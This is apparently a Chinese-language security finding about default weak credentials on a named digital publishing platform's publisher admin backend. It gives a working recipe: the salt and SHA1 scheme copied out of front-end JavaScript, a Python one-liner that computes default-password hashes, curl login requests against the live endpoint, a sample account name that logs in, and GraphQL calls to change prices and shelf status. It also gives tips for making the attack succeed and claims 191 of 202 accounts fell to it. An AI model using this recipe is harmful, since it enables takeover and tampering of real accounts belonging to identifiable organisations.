# DCD 数字内容发行平台 出版社管理员后台默认弱凭据（盐硬编码前端 + <昵称>123456）

## 前置条件
- 无需任何账号/登录态/token/签名：登录接口无签名校验、无验证码、无频率限制
- 密码盐与哈希算法硬编码在公开前端静态资源，可离线计算口令哈希
- 账号列表可非预期直读（GraphQL query{userInfoList(ids)}，见 finding#156），或按昵称猜测

## 密码算法（从前端 chunk 提取）
前端文件 17.c63755fafc4f56d49119.js 内：
```
password = i( e.loginData.password.toLowerCase() + "fnmHKR36#%^f3B&￥#%" )   // i = SHA1
```
即：hash = sha1( (明文密码转小写) + 盐 ).hexdigest().upper()
盐：fnmHKR36#%^f3B&￥#%（含全角人民币符号 ￥，照抄 JS 原文）

## 复现步骤
### 1) 提取盐与算法（可选，已给出）
curl -sk https://dcdgateway.keledge.com/static/js/17.c63755fafc4f56d49119.js | grep -o 'password[^;]*'

### 2) 计算默认口令哈希
python3 -c "import hashlib;print(hashlib.sha1(('123456'+'fnmHKR36#%^f3B&￥#%').encode()).hexdigest().upper())"
# → E7D78BA3F326E51B2322E2E1B4544D6B3C4C4779

默认口令规则：纯 123456，或 <昵称>123456（如 bjsdwh123456、fddxcb123456）
实测 202 个出版社管理员账号中 191 个命中（45 个共享 123456，146 个 <昵称>123456）

### 3) 登录
curl -sk -X POST 'https://dcdgateway.keledge.com/transfer/dcd/net/user/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'username=<昵称>&password=<SHA1大写hex>'

判据：HTTP 200 + {"Success":true,"Code":200,"Data":{"NickName":"<昵称>","AqrId":...}}
示例：username=gdrm&password=E7D78BA3F326E51B2322E2E1B4544D6B3C4C4779
→ {"Success":true,"Code":200,"Data":{"NickName":"gdrm","AqrId":770826922346156032,"AqrExternalId":"P00127-01","Id":770826922371321856}}

### 4) 登录后越权面（发行管理后台）
query{content(id:"1145421289867968512"){MinPrice MaxPrice Skus{Id IsOnShelf}}}
→ MinPrice=19.8, MaxPrice=19.8, Skus[0].IsOnShelf=1（价格与上下架字段可读）
updateContent mutation 接受 minPrice/maxPrice 参数，可改价/上下架内容

## 失败常见原因
- 盐写错：含全角 ￥（U+FFE5），不是半角 ¥（U+00A5），务必从 JS 原文复制
- 明文密码未转小写：算法是 password.toLowerCase() 后才拼盐
- 哈希大小写：提交 hexdigest().upper()，登录接口比对大写
- username 拼错：账号即 NickName，不是 AqrId/AqrExternalId